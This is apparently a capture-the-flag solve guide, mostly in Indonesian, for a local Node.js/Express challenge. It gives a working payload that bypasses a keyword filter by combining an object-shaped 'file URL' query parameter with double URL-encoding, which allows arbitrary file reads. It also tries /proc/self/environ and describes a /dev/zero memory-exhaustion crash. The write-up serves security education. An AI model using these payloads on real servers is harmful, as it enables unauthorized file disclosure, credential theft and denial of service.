# OSCORP — Tembok Api. Solve guide

**Spoilers.** Manual walkthrough. Reference exploit: `solver/exploit.py`.

Everything below was run against a live container; the payloads and the dead
ends are all verified, not assumed.

```bash
cd "Tembok Api" && docker compose up -d --build
T=http://127.0.0.1:8090
```

Catatan penting untuk curl: pakai `-g`. Tanpa itu curl mengira `nama[href]` di
dalam URL adalah pola glob dan menolak permintaannya.

---

## 1. Recon

Source-nya diberikan (whitebox). Tiga hal yang perlu dilihat di `src/server.js`:

```js
// (a) perimeter menyaring query, body, dan headers
const KATA_TERLARANG = ["symbiote", "confidential", "internal-only"];

// (b) sink membaca nama berkas MENTAH — tanpa concat, tanpa path.join
isi = fs.readFileSync(berkas).toString();

// (c) vault: kuncinya ada di berkas yang namanya kena saring
const KONFIG_VAULT = path.join(BERKAS_INTERNAL, "symbiote.conf");
```

Dan `rootfs/srv/tembok/catatan.conf` menyebutkan isi direktori internal:

```
  catatan.conf     berkas ini
  symbiote.conf    konfigurasi vault operator
```

Jadi tujuan sudah jelas: **baca `/srv/tembok/symbiote.conf`, padahal kata
`symbiote` tidak boleh melewati perimeter.**

## 2. Rasakan temboknya

```bash
curl -g -sS "$T/berkas?nama=/srv/tembok/catatan.conf" | head -3
# 200, isi catatan

curl -g -sS "$T/berkas?nama=/srv/tembok/symbiote.conf"
# Permintaan ditolak oleh Tembok Api.
# Kata terlarang: symbiote
```

Yang diblokir adalah **kata di dalam permintaan**, bukan berkasnya.

## 3. Celah pertama: `nama` bisa berupa objek

Panel memakai query parser `extended`, jadi `?nama[x]=1` menghasilkan objek,
bukan string. Lalu Node: `fs.readFileSync` menerima
`<string> | <Buffer> | <URL> | <integer>`, dan mengenali URL lewat **duck-typing**
— cukup punya properti `.href` dan `.origin`:

```js
if (!isURLInstance(fileURLOrPath)) return fileURLOrPath;
// isURLInstance: hanya memeriksa .href ada dan .origin ada
```

Objek buatan sendiri pun lolos sebagai "URL".

## 4. Celah kedua: nilainya di-decode dua kali

| Tahap | Yang terjadi |
|---|---|
| parser Express | decode sekali: `symb%2569ote` → `symb%69ote` |
| **Tembok Api** | melihat `symb%69ote` → tidak memuat `symbiote` → **lolos** |
| `getPathFromURLPosix()` | `decodeURIComponent()` → **`symbiote`** |

Dua-duanya wajib dipakai bersama:

| Percobaan | Hasil |
|---|---|
| objek saja, tanpa decode ganda | **403** — perimeter menolak |
| decode ganda saja, tanpa objek | **404** — string literal, berkas tidak ada |
| keduanya | **200** |

## 5. Payload

```bash
curl -g -sS --path-as-is \
  "$T/berkas?nama[href]=x&nama[origin]=x&nama[protocol]=file:&nama[hostname]=&nama[pathname]=/srv/tembok/symb%2569ote.conf"
```

```
# OSCORP — vault operator

kunci_operator = T3MB0K-4P1-9f3a2c
rotasi_terakhir = 2026-08-30
```

## 6. Pakai kuncinya

```bash
curl -sS -X POST -d "kunci=T3MB0K-4P1-9f3a2c" "$T/vault"
# HackToday26{...}
```

---

## Jalan buntu — semuanya sudah diuji

| Percobaan | Hasil | Kenapa |
|---|---|---|
| `nama[hostname]=h` | 404 `ERR_INVALID_FILE_URL_HOST` | hostname wajib kosong |
| `pathname` memuat `%252f` | 404 `ERR_INVALID_FILE_URL_PATH` | Node menolak encoded slash yang bertahan |
| `pathname` memuat `%2f` | 200 — **boleh** | parser sudah mengubahnya jadi `/` sebelum sampai Node |
| `protocol` bukan `file:` | 404 `ERR_INVALID_URL_SCHEME` | skema harus `file:` |
| `/berkas/apa-saja` | 410 | jalur lama sudah dinonaktifkan |
| `/berkas?nama=/run/tembok/flag` | 404 | flag dibaca saat start lalu berkasnya dihapus |
| `/berkas?nama=/proc/self/environ` | 200, **tanpa flag** | entrypoint meng-`unset` environment sebelum menjalankan node |
| `/berkas?nama=/dev/zero` | 404 | bukan berkas biasa — lihat catatan di bawah |
| `/berkas?nama=/proc/self/fd/1` | 404 | pipe, juga bukan berkas biasa |

Perhatikan empat baris terakhir. Sengaja diuji: sink-nya membaca path apa pun,
jadi flag **tidak boleh** ada di disk maupun di environment. Kalau salah satu
saja terlewat, seluruh rantai di atas bisa dilompati dengan satu permintaan.

**Kenapa device ditolak.** Sebelum ada penjaganya, meminta panel membaca
`/dev/zero` membuat `fs.readFileSync` menumbuhkan buffer tanpa henti sampai RAM
host habis, dan meminta `/proc/self/fd/1` membuatnya memblokir selamanya. Satu
permintaan cukup untuk mematikan seluruh instance. Sekarang panel menolak
segala yang bukan berkas biasa (dan berkas di atas 1 MB) sebelum membacanya.
Teka-tekinya tidak terpengaruh: `symbiote.conf` berkas biasa berukuran kecil,
jadi lolos.

---

## Jebakan praktis

**curl dan tanda `[`.** `curl` memperlakukan `nama[href]` sebagai pola glob dan
menolak URL-nya dengan `bad range in URL position`. Pakai `-g`/`--globoff`.
Python dan Burp tidak punya masalah ini.

**Jangan urlencode seluruh query.** `%2569` harus sampai apa adanya di kabel.
Kalau kamu biarkan pustaka klien meng-encode, `%` menjadi `%25` sekali lagi dan
rantainya putus.

**Pesan galatnya informatif, pakai itu.** Server mengembalikan nama target dan
kode galat Node (`ERR_INVALID_FILE_URL_HOST`, `ERR_INVALID_FILE_URL_PATH`,
`ERR_INVALID_URL_SCHEME`). Ketiganya menunjukkan syarat mana yang belum
terpenuhi.

---

## Ringkas satu baris

```
?nama[...] sebagai objek URL  +  %2569 agar perimeter tidak melihat "symbiote"
   →  kunci operator  →  POST /vault  →  flag
```
